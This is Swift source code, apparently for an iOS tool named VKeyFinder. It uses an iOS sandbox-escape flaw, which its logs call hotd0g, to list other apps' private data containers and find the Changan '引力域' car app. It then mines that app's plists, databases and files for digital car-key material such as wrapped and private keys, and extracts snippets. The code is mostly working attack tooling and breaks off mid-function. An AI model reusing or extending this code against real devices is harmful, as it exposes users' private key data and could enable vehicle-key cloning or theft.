import Foundation
import CryptoKit

/// Background-only scanner. Every instance is used by one queue and owns its counters.
final class VKeyScanner: @unchecked Sendable {
    typealias HDDict = [AnyHashable: Any]

    // MARK: - Target and policy constants

    static let targetBundleID = "com.changan.uni"
    static let applicationRoot = "/private/var/mobile/Containers/Data/Application"
    static let appGroupRoot = "/private/var/mobile/Containers/Shared/AppGroup"
    private static let metadataName = ".com.apple.mobile_container_manager.metadata.plist"
    private static let sqliteMagic = Data("SQLite format 3\0".utf8)
    private static let binaryPlistMagic = Data("bplist00".utf8)

    private struct KeywordSpec {
        let term: String
        let strong: Bool
        let weight: Int
    }

    /// Ordered by signal strength. Matching is ASCII case-insensitive.
    private static let keywordSpecs: [KeywordSpec] = [
        KeywordSpec(term: "chanvk1", strong: true, weight: 120),
        KeywordSpec(term: "wrapkey", strong: true, weight: 100),
        KeywordSpec(term: "privkey", strong: true, weight: 100),
        KeywordSpec(term: "cywallid", strong: true, weight: 95),
        KeywordSpec(term: "personid", strong: true, weight: 90),
        KeywordSpec(term: "kcom", strong: true, weight: 85),
        KeywordSpec(term: "discval", strong: true, weight: 85),
        KeywordSpec(term: "krindex", strong: true, weight: 80),
        KeywordSpec(term: "keycomderivedata", strong: true, weight: 80),
        KeywordSpec(term: "gdvkeyinfo", strong: true, weight: 110),
        KeywordSpec(term: "vkeyinfo", strong: true, weight: 90),
        KeywordSpec(term: "rootkeyindex", strong: true, weight: 90),
        KeywordSpec(term: "certspin", strong: true, weight: 85),
        KeywordSpec(term: "usedcounts", strong: true, weight: 80),
        KeywordSpec(term: "writeuuid", strong: false, weight: 40),
        KeywordSpec(term: "indicateuuid", strong: false, weight: 40),
        KeywordSpec(term: "privatekey", strong: false, weight: 50),
        KeywordSpec(term: "vkey_store", strong: true, weight: 75),
        KeywordSpec(term: "cywall_store", strong: true, weight: 75),
        KeywordSpec(term: "dk_vkey", strong: true, weight: 75),
        KeywordSpec(term: "usercert", strong: true, weight: 60),
        KeywordSpec(term: "dk_share_key", strong: false, weight: 55),
        KeywordSpec(term: "rkindex", strong: false, weight: 40),
        KeywordSpec(term: "serialnumber", strong: false, weight: 35),
        KeywordSpec(term: "useridhashdata", strong: false, weight: 40),
        KeywordSpec(term: "cywall", strong: false, weight: 40),
        KeywordSpec(term: "vkey", strong: false, weight: 30),
        KeywordSpec(term: "store.db", strong: false, weight: 30),
        KeywordSpec(term: "dk_share_device", strong: false, weight: 30),
        KeywordSpec(term: "ble_target", strong: false, weight: 20)
    ]

    private static let strongTerms: Set<String> = Set(keywordSpecs.filter(\.strong).map(\.term))

    private static let candidateExtensions: Set<String> = [
        "plist", "json", "xml", "sqlite", "sqlite3", "db", "db-wal", "db-shm",
        "sqlite-wal", "sqlite-shm", "wal", "shm", "journal", "realm", "txt", "log",
        "key", "pem", "der", "cer", "p12", "pfx", "dat", "bin", "data", "conf",
        "config", "ini", "cfg", "properties", "yaml", "yml", "backup", "bak",
        "archive", "nsdata", "keyedarchive"
    ]

    private static let databaseExtensions: Set<String> = [
        "sqlite", "sqlite3", "db", "db-wal", "db-shm", "sqlite-wal", "sqlite-shm",
        "wal", "shm", "journal", "realm"
    ]

    private static let skippedFileExtensions: Set<String> = [
        "png", "jpg", "jpeg", "gif", "webp", "heic", "heif", "bmp", "tiff", "tif",
        "ico", "svg", "mp4", "mov", "m4v", "avi", "mkv", "mp3", "m4a", "aac",
        "wav", "caf", "aiff", "ttf", "otf", "woff", "woff2", "pdf", "zip", "gz",
        "tar", "tgz", "7z", "rar", "dmg", "nib", "car", "metallib", "dylib", "so",
        "a", "o", "swiftmodule", "swiftdoc", "bc", "map", "ds_store"
    ]

    private static let skippedDirectoryNames: Set<String> = ["Frameworks", "PlugIns", "_CodeSignature"]
    private static let skippedDirectoryExtensions: Set<String> = ["app", "framework", "bundle", "xpc", "appex", "dsym"]

    // MARK: - Local types

    private struct CandidateFile {
        let path: String
        let relativePath: String
        let name: String
        let ext: String
        let size: UInt64
        let priority: Int
        let pathKeywords: [String]
    }

    private struct DirectoryItem {
        let path: String
        let relativePath: String
        let depth: Int
    }

    private struct FlattenedValue {
        let path: String
        let text: String
    }

    private struct ChunkRead {
        let ok: Bool
        let data: Data
        let totalSize: UInt64
        let errno: Int32
    }

    private struct SmallRead {
        let data: Data?
        let errno: Int32
    }

    // MARK: - State

    private let limits: ScanLimits
    private let log: (String) -> Void

    private var startedAt = Date()
    private var scannedFiles = 0
    private var scannedBytes: UInt64 = 0
    private var remainingBudget: UInt64
    private var visitedDirectories = 0
    private var skippedFiles = 0
    private var noiseSkipped = 0
    private var truncated = false
    private var results: [FinderResult] = []
    private var containers: [ContainerMatch] = []
    private var seenResultPaths = Set<String>()

    private var appRootGrantOK = false
    private var groupRootGrantOK = false
    private var appRootListingOK = false
    private var groupRootListingOK = false

    private var perContainerGrantAttempts = 0
    private var perContainerGrantSuccesses = 0
    private var listFailureCount = 0
    private var metadataReadFailureCount = 0
    private var metadataParseFailureCount = 0
    private var readFailureCount = 0
    private var partialFileCount = 0

    init(limits: ScanLimits = .default, log: @escaping (String) -> Void) {
        self.limits = limits
        self.log = log
        self.remainingBudget = limits.maxTotalReadBytes
    }

    // MARK: - Entry point

    func run() -> ScanReport {
        startedAt = Date()
        log("VKeyFinder 启动；目标 bundle id \(Self.targetBundleID)")
        let identity = Self.hdDict(hd_identity())
        log("设备: \(identity.hdString("machine")) · iOS \(identity.hdString("os")) (\(identity.hdString("build"))) · uid=\(identity.hdInt("uid")) · bundle=\(identity.hdString("bundleID"))")
        log("边界: hotd0g 覆盖 mobile 的 Containers / Media / Library；Keychain、TCC、live Health 不可读。本工具只读。")

        log("步骤 1/4: hd_connect")
        let connect = Self.hdDict(hd_connect())
        let connected = connect.hdBool("ok")
        log("hd_connect: ok=\(connected) protocolReal=\(connect.hdBool("protocolReal")) control=\(connect.hdString("control")) shortcutCount=\(connect.hdInt("shortcutCount"))")
        guard connected else {
            let error = connect.hdString("error").isEmpty ? "control 无回复或 XPC 代理为空" : connect.hdString("error")
            let status = ScanStatus(
                outcome: .connectionFailed,
                title: "连接失败 · 系统已修复或不受影响",
                detail: "hd_connect 未建立可用 XPC 代理：\(error)。",
                advice: "确认设备在 hotd0g 的受影响范围（上游 README 快照：iOS 15.0–27.3 (RC)）；查看日志确认 siriactionsd 入口与 control 回复。",
                systemImage: "exclamationmark.triangle.fill"
            )
            return makeReport(status: status)
        }

        log("步骤 2/4: 查找引力域容器")
        let appMatches = discoverApplicationContainers()
        let groupMatches = discoverAppGroups()
        let merged = (appMatches + groupMatches).sorted { lhs, rhs in
            let leftRank = Self.matchRank(lhs)
            let rightRank = Self.matchRank(rhs)
            if leftRank != rightRank { return leftRank > rightRank }
            return lhs.identifier.localizedCaseInsensitiveCompare(rhs.identifier) == .orderedAscending
        }
        containers = merged
        log("metadata 结果: Application \(appMatches.count) 个，AppGroup \(groupMatches.count) 个；单容器授权 \(perContainerGrantSuccesses)/\(perContainerGrantAttempts) 成功")

        guard !merged.isEmpty else {
            return makeReport(status: noContainerStatus())
        }

        log("步骤 3/4: 扫描命中容器")
        for container in merged {
            if results.count >= limits.maxResults {
                truncated = true
                log("结果达到上限 \(limits.maxResults)，停止继续扫描")
                break
            }
            if remainingBudget == 0 {
                truncated = true
                log("总读取预算耗尽（\(limits.maxTotalReadBytes.byteText)），停止继续扫描")
                break
            }
            scanContainer(container)
        }

        log("步骤 4/4: 汇总（跳过日志/噪声文件 \(noiseSkipped) 个）")
        let likelyCount = results.filter(\.likelyKeyMaterial).count
        return makeReport(status: resultStatus(likelyCount: likelyCount))
    }

    // MARK: - Discovery

    private func discoverApplicationContainers() -> [ContainerMatch] {
        let root = Self.applicationRoot
        let grant = Self.hdDict(hd_photos_grant(root))
        appRootGrantOK = grant.hdBool("ok")
        logGrant(route: "Application 根", grant: grant)

        let listing = Self.hdDict(hd_list(root))
        let entries = Self.entryList(listing)
        appRootListingOK = listing.hdBool("ok") || !entries.isEmpty
        if listing.hdBool("ok") {
            log("hd_list Application 根: entries=\(entries.count) complete=\(listing.hdBool("complete"))")
        } else {
            log("hd_list Application 根: ok=false errno=\(listing.hdInt("errnoValue")) entries=\(entries.count)")
        }
        guard !entries.isEmpty else {
            log("Application 根没有可枚举的 UUID 容器")
            return []
        }

        var found: [ContainerMatch] = []
        for entry in entries {
            guard entry.hdBool("isDir"), !entry.hdBool("isLink") else { continue }
            let name = entry.hdString("name")
            guard UUID(uuidString: name) != nil else { continue }
            let containerPath = entry.hdString("path").isEmpty ? root + "/" + name : entry.hdString("path")
            let metaPath = containerPath + "/" + Self.metadataName
            guard let metadata = readMetadata(path: metaPath, containerPath: containerPath, rootGrantOK: appRootGrantOK) else { continue }
            let identifier = Self.stringValue(metadata["MCMMetadataIdentifier"])
            guard !identifier.isEmpty else { continue }
            let lower = identifier.lowercased()
            guard lower == Self.targetBundleID || lower.hasPrefix("com.changan.") else { continue }
            let match = ContainerMatch(
                path: containerPath,
                identifier: identifier,
                isAppGroup: false,
                metadataPath: metaPath,
                isExactTarget: lower == Self.targetBundleID
            )
            found.append(match)
            log("Application metadata 命中: \(identifier) @ \(name)")
        }
        log("Application 容器命中 \(found.count) 个（com.changan.uni 优先，容忍 com.changan.*）")
        return found
    }

    private func discoverAppGroups() -> [ContainerMatch] {
        let root = Self.appGroupRoot
        let grant = Self.hdDict(hd_photos_grant(root))
        groupRootGrantOK = grant.hdBool("ok")
        logGrant(route: "AppGroup 根", grant: grant)

        let listing = Self.hdDict(hd_list(root))
        let entries = Self.entryList(listing)
        groupRootListingOK = listing.hdBool("ok") || !entries.isEmpty
        if listing.hdBool("ok") {
            log("hd_list AppGroup 根: entries=\(entries.count) complete=\(listing.hdBool("complete"))")
        } else {
            log("hd_list AppGroup 根: ok=false errno=\(listing.hdInt("errnoValue")) entries=\(entries.count)")
        }
        guard !entries.isEmpty else {
            log("AppGroup 根没有可枚举的 UUID 容器")
            return []
        }

        var found: [ContainerMatch] = []
        for entry in entries {
            guard entry.hdBool("isDir"), !entry.hdBool("isLink") else { continue }
            let name = entry.hdString("name")
            guard UUID(uuidString: name) != nil else { continue }
            let containerPath = entry.hdString("path").isEmpty ? root + "/" + name : entry.hdString("path")
            let metaPath = containerPath + "/" + Self.metadataName
            guard let metadata = readMetadata(path: metaPath, containerPath: containerPath, rootGrantOK: groupRootGrantOK) else { continue }
            let identifier = Self.stringValue(metadata["MCMMetadataIdentifier"])
            guard Self.matchesUniGroup(identifier) else { continue }
            let match = ContainerMatch(
                path: containerPath,
                identifier: identifier,
                isAppGroup: true,
                metadataPath: metaPath,
                isExactTarget: false
            )
            found.append(match)
            log("AppGroup metadata 命中: \(identifier) @ \(name)")
        }
        log("AppGroup 容器命中 \(found.count) 个（group id 含 changan / uni）")
        return found
    }

    private static func matchRank(_ match: ContainerMatch) -> Int {
        let lower = match.identifier.lowercased()
        let tokens = lower.components(separatedBy: CharacterSet.alphanumerics.inverted)
        var rank = 0
        if lower == targetBundleID { rank += 1000 }
        if lower.contains("changan") && tokens.contains("uni") { rank += 800 }
        if !match.isAppGroup { rank += 100 }
        if match.isExactTarget { rank += 10 }
        return rank
    }

    private static func matchesUniGroup(_ identifier: String) -> Bool {
        let lower = identifier.lowercased()
        if lower.isEmpty { return false }
        if lower.contains("changan") { return true }
        let tokens = lower.components(separatedBy: CharacterSet.alphanumerics.inverted)
        return tokens.contains("uni")
    }

    private func readMetadata(path: String, containerPath: String, rootGrantOK: Bool) -> [String: Any]? {
        if !rootGrantOK {
            grantContainer(containerPath)
        }
        var attempt = readSmallFile(path: path, maxBytes: 1024 * 1024)
        if attempt.data == nil, rootGrantOK, attempt.errno == 1 || attempt.errno == 13 {
            grantContainer(containerPath)
            attempt = readSmallFile(path: path, maxBytes: 1024 * 1024)
        }
        guard let data = attempt.data else {
            metadataReadFailureCount += 1
            if metadataReadFailureCount <= 12 {
                log("metadata 读取失败: \(shortPath(path)) errno=\(attempt.errno)")
            }
            return nil
        }
        var format = PropertyListSerialization.PropertyListFormat.xml
        guard let object = try? PropertyListSerialization.propertyList(from: data, options: [], format: &format),
              let dictionary = object as? [String: Any] else {
            metadataParseFailureCount += 1
            if metadataParseFailureCount <= 12 {
                log("metadata 解析失败: \(shortPath(path)) bytes=\(data.count)")
            }
            return nil
        }
        return dictionary
    }

    private func grantContainer(_ path: String) {
        perContainerGrantAttempts += 1
        let grant = Self.hdDict(hd_photos_grant(path))
        if grant.hdBool("ok") {
            perContainerGrantSuccesses += 1
        } else if perContainerGrantAttempts <= 12 {
            log("单容器 hd_photos_grant 失败: \(shortPath(path)) state=\(grant.hdString("state")) error=\(grant.hdString("error"))")
        }
    }

    // MARK: - File enumeration and candidate ranking

    private func scanContainer(_ container: ContainerMatch) {
        log("扫描容器 [\(container.sourceLabel)] \(container.identifier): \(shortPath(container.path))")
        let candidates = collectCandidates(in: container)
        log("候选文件 \(candidates.count) 个（容器 \(container.identifier)）")
        for candidate in candidates {
            if results.count >= limits.maxResults {
                truncated = true
                log("结果达到上限 \(limits.maxResults)，停止继续读取")
                break
            }
            if remainingBudget == 0 {
                truncated = true
                log("总读取预算耗尽（\(limits.maxTotalReadBytes.byteText)），停止继续读取")
                break
            }
            if let result = scanCandidate(candidate, container: container) {
                if seenResultPaths.insert(result.path).inserted {
                    results.append(result)
                    log("命中 [\(result.likelyKeyMaterial ? "疑似" : "候选")] \(shortPath(result.path)): \(result.matchedKeywords.joined(separator: ", "))")
                }
            }
        }
    }

    private func collectCandidates(in container: ContainerMatch) -> [CandidateFile] {
        var queue: [DirectoryItem] = [DirectoryItem(path: container.path, relativePath: "", depth: 0)]
        var head = 0
        var candidates: [CandidateFile] = []
        var hitFileLimit = false

        while head < queue.count {
            if visitedDirectories >= limits.maxDirectories {
                truncated = true
                log("目录访问达到上限 \(limits.maxDirectories)，停止继续枚举")
                break
            }
            let current = queue[head]
            head += 1
            visitedDirectories += 1

            let listing = Self.hdDict(hd_list(current.path))
            let entries = Self.entryList(listing)
            if !listing.hdBool("ok") {
                listFailureCount += 1
                if listFailureCount <= 12 {
                    log("hd_list 失败: \(shortPath(current.path)) errno=\(listing.hdInt("errnoValue")) entries=\(entries.count)")
                }
            }

            for entry in entries {
                let name = entry.hdString("name")
                if name.isEmpty || name == "." || name == ".." { continue }
                let path = entry.hdString("path").isEmpty ? current.path + "/" + name : entry.hdString("path")
                let relative = current.relativePath.isEmpty ? name : current.relativePath + "/" + name

                if entry.hdBool("isLink") {
                    skippedFiles += 1
                    continue
                }

                if entry.hdBool("isDir") {
                    let depth = current.depth + 1
                    if depth > limits.maxDepth {
                        truncated = true
                        skippedFiles += 1
                        continue
                    }
                    let ext = (name as NSString).pathExtension.lowercased()
                    if Self.skippedDirectoryNames.contains(name) || Self.skippedDirectoryExtensions.contains(ext) {
                        skippedFiles += 1
                        continue
                    }
                    queue.append(DirectoryItem(path: path, relativePath: relative, depth: depth))
                    continue
                }

                let size = entry.hdUInt64("size")
                if size == 0 { continue }
                guard let candidate = makeCandidate(path: path, relativePath: relative, size: size) else {
                    skippedFiles += 1
                    continue
                }
                if candidates.count >= limits.maxFilesPerContainer {
                    truncated = true
                    hitFileLimit = true
                    break
                }
                candidates.append(candidate)
            }

            if hitFileLimit {
                log("容器候选文件达到上限 \(limits.maxFilesPerContainer): \(container.identifier)")
                break
            }
        }

        candidates.sort { lhs, rhs in
            if lhs.priority != rhs.priority { return lhs.priority > rhs.priority }
            if lhs.size != rhs.size { return lhs.size < rhs.size }
            return lhs.path < rhs.path
        }
        return candidates
    }

    private func makeCandidate(path: String, relativePath: String, size: UInt64) -> CandidateFile? {
        let name = (path as NSString).lastPathComponent
        let ext = (name as NSString).pathExtension.lowercased()
        if Self.skippedFileExtensions.contains(ext) { return nil }

        let lowerPath = relativePath.lowercased()
        // 引力域会在 Documents/Log/BluetoothKey 写入大量扫描日志；它们只包含
        // vkey/privateKey 等功能位文案，不是钥匙材料，直接作为噪声跳过。
        if ext == "log" || lowerPath.contains("documents/log/") || lowerPath.split(separator: "/").contains("log") {
            noiseSkipped += 1
            return nil
        }
        let pathHits = Self.keywordSpecs.map(\.term).filter { lowerPath.contains($0) }
        let isDocuments = lowerPath.hasPrefix("documents/") || lowerPath.contains("/documents/")
        let isPreferences = lowerPath.hasPrefix("library/preferences/") || lowerPath.contains("/preferences/")
        let isApplicationSupport = lowerPath.hasPrefix("library/application support/") || lowerPath.contains("/application support/")
        let isPreferredDirectory = isPreferences || isApplicationSupport || isDocuments
        let isCandidateExtension = Self.candidateExtensions.contains(ext)
        let isSmall = size <= 512 * 1024
        guard !pathHits.isEmpty || isPreferredDirectory || isCandidateExtension || isSmall else { return nil }

        var priority = 0
        if isPreferences { priority += 120 }
        if isApplicationSupport { priority += 110 }
        if isDocuments { priority += 100 }
        if lowerPath.hasPrefix("library/") || lowerPath.contains("/library/") { priority += 35 }
        if lowerPath.contains("/caches/") || lowerPath.contains("/webkit/") || lowerPath.contains("/httpstorages/") { priority -= 40 }
        if pathHits.contains(where: { Self.strongTerms.contains($0) }) {
            priority += 100
        } else if !pathHits.isEmpty {
            priority += 55
        }
        if Self.databaseExtensions.contains(ext) { priority += 90 }
        if isCandidateExtension { priority += 60 }
        if ext.isEmpty { priority += 15 }
        if size <= 256 * 1024 {
            priority += 10
        } else if size > UInt64(limits.maxSQLiteBytes) {
            priority -= 25
        }

        return CandidateFile(
            path: path,
            relativePath: relativePath,
            name: name,
            ext: ext,
            size: size,
            priority: priority,
            pathKeywords: pathHits
        )
    }

    // MARK: - File reads

    private func readCandidateData(_ file: CandidateFile) -> Data? {
        guard remainingBudget > 0 else {
            truncated = true
            return nil
        }
        let available = remainingBudget
        let textCap = UInt64(limits.maxTextBytes)
        let sqliteCap = UInt64(limits.maxSQLiteBytes)
        let firstTarget = min(min(file.size, UInt64(limits.readChunkBytes)), min(textCap, available))
        guard firstTarget > 0 else { return nil }

        var data = Data()
        var failed = !appendChunks(path: file.path, start: 0, length: firstTarget, into: &data)
        if data.isEmpty {
            skippedFiles += 1
            if failed {
                readFailureCount += 1
                if readFailureCount <= 12 {
                    log("读取失败: \(shortPath(file.path)) bytes=0/\(firstTarget)")
                }
            }
            return nil
        }

        let sqliteMagic = data.starts(with: Self.sqliteMagic)
        let databaseLike = sqliteMagic || Self.databaseExtensions.contains(file.ext)
        var desired = min(file.size, textCap)
        if databaseLike && file.size <= sqliteCap {
            desired = file.size
        }
        let target = min(desired, available)
        if UInt64(data.count) < target && !failed {
            let rest = target - UInt64(data.count)
            if !appendChunks(path: file.path, start: UInt64(data.count), length: rest, into: &data) {
                failed = true
            }
        }

        let readBytes = UInt64(data.count)
        scannedFiles += 1
        scannedBytes += readBytes
        remainingBudget -= min(remainingBudget, readBytes)

        if failed {
            readFailureCount += 1
            if readFailureCount <= 12 {
                log("读取中断: \(shortPath(file.path)) bytes=\(readBytes)/\(desired)")
            }
        }
        if readBytes < desired {
            truncated = true
        }
        if readBytes < file.size {
            truncated = true
            partialFileCount += 1
        }
        return data.isEmpty ? nil : data
    }

    private func appendChunks(path: String, start: UInt64, length: UInt64, into data: inout Data) -> Bool {
        guard length > 0 else { return true }
        let end = start + length
        var offset = start
        while offset < end {
            let want = Int(min(UInt64(limits.readChunkBytes), end - offset))
            let chunk = readChunk(path: path, offset: offset, maxBytes: want)
            guard chunk.ok else { return false }
            if chunk.data.isEmpty { return true }
            let accepted = chunk.data.prefix(want)
            data.append(contentsOf: accepted)
            offset += UInt64(accepted.count)
            if accepted.count < want { return true }
        }
        return true
    }

    private func readChunk(path: String, offset: UInt64, maxBytes: Int) -> ChunkRead {
        let raw = Self.hdDict(hd_read(path, offset, UInt64(maxBytes)))
        let ok = raw.hdBool("ok")
        let data = Self.dataValue(raw["data"]) ?? Data()
        let total = raw.hdUInt64("size")
        let code = Int32(raw.hdInt("errnoValue"))
        return ChunkRead(ok: ok, data: data, totalSize: total, errno: code)
    }

    private func readSmallFile(path: String, maxBytes: Int) -> SmallRead {
        var data = Data()
        var offset = 0
        var lastErrno: Int32 = 0
        while data.count < maxBytes {
            let want = min(limits.readChunkBytes, maxBytes - data.count)
            let chunk = readChunk(path: path, offset: UInt64(offset), maxBytes: want)
            if !chunk.ok {
                lastErrno = chunk.errno
                if data.isEmpty { return SmallRead(data: nil, errno: lastErrno) }
                break
            }
            if chunk.data.isEmpty { break }
            data.append(chunk.data)
            offset += chunk.data.count
            if chunk.data.count < want { break }
        }
        return SmallRead(data: data.isEmpty ? nil : data, errno: lastErrno)
    }

    // MARK: - Content search

    private func scanCandidate(_ file: CandidateFile, container: ContainerMatch) -> FinderResult? {
        guard let data = readCandidateData(file), !data.isEmpty else { return nil }

        var reasons: [String] = []
        var snippets: [String] = []
        var snippetSet = Set<String>()
        var matched = Set<String>()
        var rawMatched = Set<String>()
        var plistMatched = Set<String>()

        if !file.pathKeywords.isEmpty {
            reasons.append("文件名/路径命中: \(file.pathKeywords.joined(separator: ", "))")
        }
        if data.starts(with: Self.sqliteMagic) {
            reasons.append("SQLite 数据库 (magic)")
        }

        // Raw bytes: JSON / XML / SQLite / text / binary plists.
        // Note: Data.range(of:options:in:) has no .caseInsensitive option on Apple Foundation.
        // Fold ASCII A-Z to a-z once, then search the folded needle in the folded buffer
        // (same byte length, so the resulting range indexes the original data).
        let foldedData = Self.asciiLowercased(data)
        for spec in Self.keywordSpecs {
            let needle = Data(spec.term.lowercased().utf8)
            var searchStart = foldedData.startIndex
            var hits = 0
            while hits < 4 && searchStart < foldedData.endIndex {
                guard let range = foldedData.range(of: needle, options: [], in: searchStart..<foldedData.endIndex) else { break }
                matched.insert(spec.term)
                rawMatched.insert(spec.term)
                if snippets.count < limits.maxSnippetsPerResult {
                    let snippet = makeDataSnippet(data: data, match: range)
                    if !snippet.isEmpty, snippetSet.insert(snippet).inserted {
                        snippets.append(snippet)
                    }
                }
                hits += 1
                let next = range.upperBound
                if next <= searchStart { break }
                searchStart = next
            }
        }

        // PropertyListSerialization + recursive flatten for string / number / data values and keys.
        let head = String(decoding: data.prefix(64), as: UTF8.self).lowercased()
        let isPlist = file.ext == "plist"
            || data.starts(with: Self.binaryPlistMagic)
            || head.contains("<plist")
        if isPlist, let plist = Self.plistObject(from: data) {
            var flattened: [FlattenedValue] = []
            flattenPlist(plist, path: "", depth: 0, out: &flattened)
            if !flattened.isEmpty {
                reasons.append("plist 解析: \(flattened.count) 个值")
            }
            for entry in flattened {
                let line = entry.path.isEmpty ? entry.text : "\(entry.path) = \(entry.text)"
                for spec in Self.keywordSpecs where !plistMatched.contains(spec.term) {
                    guard let range = line.range(of: spec.term, options: .caseInsensitive) else { continue }
                    plistMatched.insert(spec.term)
                    matched.insert(spec.term)
                    if snippets.count < limits.maxSnippetsPerResult {
                        let snippet = makeStringSnippet(line, match: range)
                        if !snippet.isEmpty, snippetSet.insert(snippet).inserted {
                            snippets.append(snippet)
                        }
                    }
                }
            }
        }

        guard !matched.isEmpty || !file.pathKeywords.isEmpty else { return nil }

        for spec in Self.keywordSpecs where matched.contains(spec.term) {
            if plistMatched.contains(spec.term) && !rawMatched.contains(spec.term) {
                reasons.append("plist 展开命中: \(spec.term)")
            } else {
                reasons.append("内容命中: \(spec.term)")
            }
        }

        var uniqueReasons: [String] = []
        var reasonSet = Set<String>()
        for reason in reasons where reasonSet.insert(reason).inserted {
            uniqueReasons.append(reason)
        }

        let orderedMatched = Self.keywordSpecs.map(\.term).filter { matched.contains($0) }
        let strongHits = matched.intersection(Self.strongTerms)
        let pathStrong = file.pathKeywords.contains(where: { Self.strongTerms.contains($0) })
        let likely = matched.contains("chanvk1")
            || strongHits.count >= 2
            || (!strongHits.isEmpty && !file.pathKeywords.isEmpty)
            || (pathStrong && !matched.isEmpty)
            || (matched.contains("vkey") && (matched.contains("cywall") || matched.contains("discval") || matched.contains("krindex") || matched.contains("store.db")))

        return FinderResult(
            path: file.path,
            size: file.size,
            reasons: uniqueReasons,
            snippets: snippets,
            likelyKeyMaterial: likely,
            containerIdentifier: container.identifier,
            isAppGroup: container.isAppGroup,
            matchedKeywords: orderedMatched
        )
    }

    /// ASCII-only case fold; preserves byte length so ranges map to the original buffer.
    private static func asciiLowercased(_ data: Data) -> Data {
        var bytes = [UInt8](data)
        for i in bytes.indices where bytes[i] >= 65 && bytes[i] <= 90 {
            bytes[i] = bytes[i] + 32
        }
        return Data(bytes)
    }

    private static func plistObject(from data: Data) -> Any? {
        var format = PropertyListSerialization.PropertyListFormat.xml
        return try? PropertyListSerialization.propertyList(from: data, options: [], format: &format)
    }

    private func flattenPlist(_ value: Any, path: String, depth: Int, out: inout [FlattenedValue]) {
        if out.count >= limits.maxPlistValues || depth > 12 { return }

        if let string = value as? String {
            out.append(FlattenedValue(path: path, text: Self.clipString(string, limit: 16000)))
            return
        }
        if let data = value as? Data {
            out.append(FlattenedValue(path: path, text: Self.describeData(data)))
            return
        }
        if let date = value as? Date {
            out.append(FlattenedValue(path: path, text: ISO8601DateFormatter().string(from: date)))
            return
        }
        if let number = value as? NSNumber {
            out.append(FlattenedValue(path: path, text: number.stringValue))
            return
        }
        if let array = value as? [Any] {
            for (index, item) in array.enumerated() {
                if out.count >= limits.maxPlistValues { break }
                flattenPlist(item, path: "\(path)[\(index)]", depth: depth + 1, out: &out)
            }
            return
        }
        if let dictionary = Self.normalizeDictionary(value) {
            for key in dictionary.keys.sorted() {
                if out.count >= limits.maxPlistValues { break }
                let childPath = path.isEmpty ? key : "\(path).\(key)"
                if let item = dictionary[key] {
                    flattenPlist(item, path: childPath, depth: depth + 1, out: &out)
                }
            }
            return
        }
        out.append(FlattenedValue(path: path, text: String(describing: value)))
    }

    private static func normalizeDictionary(_ value: Any) -> [String: Any]? {
        if let dictionary = value as? [String: Any] { return dictionary }
        if let dictionary = value as? [AnyHashable: Any] {
            var output: [String: Any] = [:]
            for (key, item) in dictionary {
                if let key = key as? String { output[key] = item }
            }
            return output
        }
        return nil
    }

    private static func describeData(_ data: Data) -> String {
        let prefix = Data(data.prefix(1024))
        if let text = String(data: prefix, encoding: .utf8), !text.isEmpty {
            let scalars = text.unicodeScalars
            let printable = scalars.filter { scalar in
                scalar.value == 9 || scalar.value == 10 || scalar.value == 13
                    || (scalar.value >= 32 && scalar.value != 127)
            }.count
            if printable * 10 >= scalars.count * 8 {
                return clipString(text, limit: 4000)
            }
        }
        let hex = prefix.prefix(256).map { String(format: "%02x", $0) }.joined()
        return "hex:\(hex)"
    }

    private static func clipString(_ text: String, limit: Int) -> String {
        if text.count <= limit { return text }
        return String(text.prefix(limit)) + "…"
    }

    private func makeDataSnippet(data: Data, match: Range<Data.Index>) -> String {
        let before = 48
        let after = 96
        let start = max(data.startIndex, match.lowerBound - before)
        let end = min(data.endIndex, match.upperBound + after)
        let slice = data.subdata(in: start..<end)
        let cleaned = Self.printable(slice)
        let prefix = start > data.startIndex ? "…" : ""
        let suffix = end < data.endIndex ? "…" : ""
        return Self.clipString(prefix + cleaned + suffix, limit: 260)
    }

    private func makeStringSnippet(_ text: String, match: Range<String.Index>) -> String {
        let before = 48
        let after = 96
        let lower = text.index(match.lowerBound, offsetBy: -before, limitedBy: text.startIndex) ?? text.startIndex
        let upper = text.index(match.upperBound, offsetBy: after, limitedBy: text.endIndex) ?? text.endIndex
        let cleaned = Self.printableText(String(text[lower..<upper]))
        let prefix = lower > text.startIndex ? "…" : ""
        let suffix = upper < text.endIndex ? "…" : ""
        return Self.clipString(prefix + cleaned + suffix, limit: 260)
    }

    private static func printable(_ data: Data) -> String {
        if let text = String(data: data, encoding: .utf8) {
            let cleaned = printableText(text)
            if !cleaned.isEmpty { return cleaned }
        }
        var bytes: [UInt8] = []
        for byte in data {
            if byte >= 32 && byte <= 126 {
                bytes.append(byte)
            } else if byte == 9 || byte == 10 || byte == 13 {
                bytes.append(32)
            } else {
                bytes.append(contentsOf: [0xC2, 0xB7])
            }
        }
        return collapseWhitespace(String(decoding: bytes, as: UTF8.self))
    }

    private static func printableText(_ text: String) -> String {
        var output = ""
        for scalar in text.unicodeScalars {
            let value = scalar.value
            if value == 9 || value == 10 || value == 13 {
                output.append(" ")
            } else if value >= 32 && value != 127 && !(0x80...0x9F).contains(value) && value != 0xFFFD {
                output.unicodeScalars.append(scalar)
            } else {
                output.append("·")
            }
        }
        return collapseWhitespace(output)
    }

    private static func collapseWhitespace(_ text: String) -> String {
        text.split(whereSeparator: { $0 == " " || $0 == "\n" || $0 == "\t" || $0 == "\r" }).joined(separator: " ")
    }

    // MARK: - Status and report

    private func noContainerStatus() -> ScanStatus {
        if !appRootListingOK && !groupRootListingOK {
            return ScanStatus(
                outcome: .accessUnavailable,
                title: "容器入口不可用 · Photos 路径未授予访问",
                detail: "hd_connect 成功，但 Application / AppGroup 根均未枚举（grant: Application \(appRootGrantOK ? "ok" : "fail")，AppGroup \(groupRootGrantOK ? "ok" : "fail")）。PhotosFileProvider 路径可能已修复，或当前系统不受影响。",
                advice: "查看日志里的 hd_photos_grant ok / token / error；换用受影响范围内的设备或系统版本复测。",
                systemImage: "lock.fill"
            )
        }
        let appText = appRootListingOK ? "已枚举" : "未枚举"
        let groupText = groupRootListingOK ? "已枚举" : "未枚举"
        return ScanStatus(
            outcome: .targetNotFound,
            title: "未找到引力域容器",
            detail: "Application 根：\(appText)；AppGroup 根：\(groupText)。未发现 com.changan.uni 或 com.changan.* 容器。官方 App 可能未安装、容器不可见，或 metadata 不可读。",
            advice: "确认引力域已安装并至少启动一次，再重扫；若系统已修复，PhotosFileProvider 路径可能不再可达。Keychain 不在 hotd0g 读取范围内。",
            systemImage: "folder.fill"
        )
    }

    private func resultStatus(likelyCount: Int) -> ScanStatus {
        if results.isEmpty {
            return ScanStatus(
